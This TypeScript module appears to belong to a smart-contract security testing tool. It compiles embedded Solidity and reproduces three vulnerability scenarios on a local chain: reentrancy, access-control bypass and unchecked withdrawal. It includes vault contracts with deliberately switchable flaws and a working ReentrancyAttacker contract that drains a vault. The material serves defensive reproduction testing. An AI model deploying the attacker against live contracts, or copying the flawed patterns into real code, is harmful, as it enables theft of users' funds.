import solc from 'solc';
import type {
  AccessControlBypassParams,
  ReentrancyVaultParams,
  ScenarioId,
  ScenarioParams,
  ScenarioWorkerOutput,
  UncheckedWithdrawalParams
} from './types.ts';

interface CompiledContract {
  abi: unknown[];
  bytecode: string;
}

const VAULT_SOL = `
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

contract TargetVault {
    mapping(address => uint256) public balances;
    bool public immutable reentrancyGuardEnabled;
    bool private locked;

    constructor(bool _guardEnabled) {
        reentrancyGuardEnabled = _guardEnabled;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdrawAll() external {
        if (reentrancyGuardEnabled) {
            require(!locked, "ReentrancyGuard: reentrant call");
            locked = true;
        }
        uint256 bal = balances[msg.sender];
        require(bal > 0, "Insufficient balance");
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok, "ETH transfer failed");
        balances[msg.sender] = 0;
        if (reentrancyGuardEnabled) {
            locked = false;
        }
    }
}

contract ReentrancyAttacker {
    TargetVault public immutable vault;
    uint256 public maxReentries;
    uint256 public count;

    constructor(address _vault) {
        vault = TargetVault(_vault);
    }

    function attack(uint256 _maxReentries) external payable {
        require(msg.value > 0, "Need seed ETH");
        maxReentries = _maxReentries;
        count = 0;
        vault.deposit{value: msg.value}();
        vault.withdrawAll();
    }

    receive() external payable {
        if (count < maxReentries && address(vault).balance >= msg.value) {
            count++;
            vault.withdrawAll();
        }
    }
}
`;

const ACCESS_CONTROL_SOL = `
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

contract ProtocolFeeConfig {
    address public owner;
    uint256 public feeBps;
    bool public immutable enforceOwner;

    constructor(bool _enforceOwner, uint256 _initialFeeBps) {
        owner = msg.sender;
        enforceOwner = _enforceOwner;
        feeBps = _initialFeeBps;
    }

    function setFeeBps(uint256 nextFeeBps) external {
        if (enforceOwner) {
            require(msg.sender == owner, "Only owner");
        }
        require(nextFeeBps <= 10000, "Fee too high");
        feeBps = nextFeeBps;
    }
}
`;

const UNCHECKED_WITHDRAWAL_SOL = `
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

contract SettlementVault {
    mapping(address => uint256) public balances;
    bool public immutable enforceBalanceCheck;

    constructor(bool _enforceBalanceCheck) {
        enforceBalanceCheck = _enforceBalanceCheck;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw(uint256 amount) external {
        if (enforceBalanceCheck) {
            require(balances[msg.sender] >= amount, "Exceeds user balance");
            balances[msg.sender] -= amount;
        } else {
            if (balances[msg.sender] >= amount) {
                balances[msg.sender] -= amount;
            } else {
                balances[msg.sender] = 0;
            }
        }
        (bool ok, ) = msg.sender.call{value: amount}("");
        require(ok, "Transfer failed");
    }
}
`;

function compileSolidity(sourceName: string, source: string): Record<string, CompiledContract> {
  const input = {
    language: 'Solidity',
    sources: { [sourceName]: { content: source } },
    settings: {
      outputSelection: {
        '*': {
          '*': ['abi', 'evm.bytecode.object']
        }
      }
    }
  };
  const output = JSON.parse(solc.compile(JSON.stringify(input))) as {
    errors?: Array<{ severity: string; formattedMessage: string }>;
    contracts?: Record<string, Record<string, { abi: unknown[]; evm: { bytecode: { object: string } } }>>;
  };

  const errors = (output.errors || []).filter((e) => e.severity === 'error');
  if (errors.length > 0) {
    throw new Error(`Solidity compilation failed: ${errors.map((e) => e.formattedMessage).join('\n')}`);
  }

  const compiled: Record<string, CompiledContract> = {};
  const fileContracts = output.contracts?.[sourceName] || {};
  for (const [name, data] of Object.entries(fileContracts)) {
    compiled[name] = {
      abi: data.abi,
      bytecode: `0x${data.evm.bytecode.object}`
    };
  }
  return compiled;
}

export async function executePredefinedScenario(
  scenarioId: ScenarioId,
  params: ScenarioParams,
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  ethers: any
): Promise<ScenarioWorkerOutput> {
  const logs: string[] = [];

  if (scenarioId === 'reentrancy-vault-v1') {
    const p = params as ReentrancyVaultParams;
    const totalAssertions = 3;
    let executedAssertions = 0;

    logs.push(`[scenario] Compiling TargetVault & ReentrancyAttacker (targetPatched=${Boolean(p.targetPatched)})`);
    const contracts = compileSolidity('Vault.sol', VAULT_SOL);
    const [victim, attackerSigner] = await ethers.getSigners();

    const VaultFactory = new ethers.ContractFactory(contracts.TargetVault.abi, contracts.TargetVault.bytecode, victim);
    const vault = await VaultFactory.deploy(Boolean(p.targetPatched));
    await vault.waitForDeployment();
    const vaultAddr = await vault.getAddress();

    const poolWei = ethers.parseEther(p.poolDepositEth);
    const attackSeedWei = ethers.parseEther(p.attackerDepositEth);

    await (await vault.connect(victim).deposit({ value: poolWei })).wait();
    const vaultBalanceBefore = await ethers.provider.getBalance(vaultAddr);
    executedAssertions++;
    logs.push(`[assert 1/3] Funded vault ${vaultAddr} with ${ethers.formatEther(vaultBalanceBefore)} ETH`);

    const AttackerFactory = new ethers.ContractFactory(
      contracts.ReentrancyAttacker.abi,
      contracts.ReentrancyAttacker.bytecode,
      attackerSigner
    );
    const attacker = await AttackerFactory.deploy(vaultAddr);
    await attacker.waitForDeployment();
    const attackerAddr = await attacker.getAddress();

    let attackSucceeded = false;
    try {
      await (await attacker.connect(attackerSigner).attack(p.reentryCount, { value: attackSeedWei })).wait();
      attackSucceeded = true;
      logs.push(`[assert 2/3] Attack transaction mined (reentryCount=${p.reentryCount})`);
    } catch (err) {
      logs.push(`[assert 2/3] Attack transaction reverted: ${err instanceof Error ? err.message.split('\n')[0] : String(err)}`);
    }
    executedAssertions++;

    const attackerContractBal = await ethers.provider.getBalance(attackerAddr);
    const drainedVictimFunds = attackSucceeded && attackerContractBal > attackSeedWei;
    executedAssertions++;
    logs.push(
      `[assert 3/3] Attacker contract balance=${ethers.formatEther(attackerContractBal)} ETH vs seed=${p.attackerDepositEth} ETH (drained=${drainedVictimFunds})`
    );

    return {
      verdict: drainedVictimFunds ? 'reproduced' : 'not_reproduced',
      vulnerabilityCategory: 'Reentrancy Vulnerability',
      executedAssertions,
      totalAssertions,
      coveragePercentage: Math.round((executedAssertions / totalAssertions) * 100),
      logs
    };
  }

  if (scenarioId === 'access-control-bypass-v1') {
    const p = params as AccessControlBypassParams;
    const totalAssertions = 3;
    let executedAssertions = 0;

    logs.push(`[scenario] Compiling ProtocolFeeConfig (targetPatched=${Boolean(p.targetPatched)})`);
    const contracts = compileSolidity('AccessControl.sol', ACCESS_CONTROL_SOL);
    const [owner, nonOwner] = await ethers.getSigners();

    const Factory = new ethers.ContractFactory(
      contracts.ProtocolFeeConfig.abi,
      contracts.ProtocolFeeConfig.bytecode,
      owner
    );
    const contract = await Factory.deploy(Boolean(p.targetPatched), 100n);
    await contract.waitForDeployment();

    const initialFee = await contract.feeBps();
    executedAssertions++;
    logs.push(`[assert 1/3] Initial feeBps=${initialFee.toString()}, owner=${owner.address}`);

    let txSucceeded = false;
    try {
      await (await contract.connect(nonOwner).setFeeBps(BigInt(p.proposedFeeBps))).wait();
      txSucceeded = true;
      logs.push(`[assert 2/3] Non-owner ${nonOwner.address} setFeeBps(${p.proposedFeeBps}) mined`);
    } catch (err) {
      logs.push(`[assert 2/3] Non-owner call reverted: ${err instanceof Error ? err.message.split('\n')[0] : String(err)}`);
    }
    executedAssertions++;

    const updatedFee = await contract.feeBps();
    const bypassed = txSucceeded && updatedFee === BigInt(p.proposedFeeBps) && updatedFee !== initialFee;
    executedAssertions++;
    logs.push(`[assert 3/3] Post-call feeBps=${updatedFee.toString()} (unauthorizedMutation=${bypassed})`);

    return {
      verdict: bypassed ? 'reproduced' : 'not_reproduced',
      vulnerabilityCategory: 'Access Control Vulnerability',
      executedAssertions,
      totalAssertions,
      coveragePercentage: Math.round((executedAssertions / totalAssertions) * 100),
      logs
    };
  }

  // unchecked-withdrawal-v1
  const p = params as UncheckedWithdrawalParams;
  const totalAssertions = 3;
  let executedAssertions = 0;

  logs.push(`[scenario] Compiling SettlementVault (targetPatched=${Boolean(p.targetPatched)})`);
  const contracts = compileSolidity('SettlementVault.sol', UNCHECKED_WITHDRAWAL_SOL);
  const [liquidityProvider, attacker] = await ethers.getSigners();

  const Factory = new ethers.ContractFactory(
    contracts.SettlementVault.abi,
    contracts.SettlementVault.bytecode,
    liquidityProvider
  );
  const vault = await Factory.deploy(Boolean(p.targetPatched));
  await vault.waitForDeployment();

  const poolLiquidity = ethers.parseEther('10.0');
  const userDeposit = ethers.parseEther(p.depositEth);
  const withdrawAmt = ethers.parseEther(p.withdrawEth);

  await (await vault.connect(liquidityProvider).deposit({ value: poolLiquidity })).wait();
  await (await vault.connect(attacker).deposit({ value: userDeposit })).wait();
  executedAssertions++;
  logs.push(`[assert 1/3] Pool funded (10 ETH) & user deposited ${p.depositEth} ETH`);

  let withdrew = false;
  try {
    await (await vault.connect(attacker).withdraw(withdrawAmt)).wait();
    withdrew = true;
    logs.push(`[assert 2/3] withdraw(${p.withdrawEth} ETH) mined`);
  } catch (err) {
    logs.push(`[assert 2/3] withdraw(${p.withdrawEth} ETH) reverted: ${err instanceof Error ? err.message.split('\n')[0] : String(err)}`);
  }
  executedAssertions++;

  const overwithdrew = withdrew && withdrawAmt > userDeposit;
  executedAssertions++;
  logs.push(`[assert 3/3] Over-withdrawal check: withdraw=${p.withdrawEth} > deposit=${p.depositEth} -> ${overwithdrew}`);

  return {
    verdict: overwithdrew ? 'reproduced' : 'not_reproduced',
    vulnerabilityCategory: 'Unchecked Withdrawal Vulnerability',
    executedAssertions,
    totalAssertions,
    coveragePercentage: Math.round((executedAssertions / totalAssertions) * 100),
    logs
  };
}
